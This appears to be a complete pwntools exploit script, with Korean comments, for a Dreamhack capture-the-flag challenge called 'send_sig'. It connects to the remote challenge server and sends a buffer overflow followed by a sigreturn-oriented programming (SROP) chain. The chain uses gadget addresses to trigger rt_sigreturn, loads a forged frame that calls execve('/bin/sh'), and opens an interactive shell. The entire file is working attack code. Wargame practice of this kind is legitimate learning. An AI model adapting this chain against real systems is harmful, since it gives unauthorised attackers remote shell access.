from pwn import *

# 환경 설정
context.log_level = 'debug'
context(arch='amd64', os='linux')

# p = process('./send_sig')
p = remote('host8.dreamhack.games', 14304)

# 가젯 및 주소
poprax = 0x4010ae
syscall = 0x4010b0
binsh = 0x402000

# Payload 
# 8바이트 더미(버퍼) + 8바이트(SFP) = 16바이트 오프셋
payload = b'A' * 16 

# sigreturn 호출
payload += p64(poprax)
payload += p64(0xf)       # sys_rt_sigreturn 번호
payload += p64(syscall)

# SROP Frame 구성
frame = SigreturnFrame()
frame.rax = 0x3b          # sys_execve
frame.rdi = binsh         # "/bin/sh"
frame.rsi = 0             # argv = 0
frame.rdx = 0             # envp = 0
frame.rip = syscall       # syscall 가젯으로 점프

payload += bytes(frame)

# 전송 및 실행
p.recvuntil(b'Signal:')
p.send(payload)

p.interactive()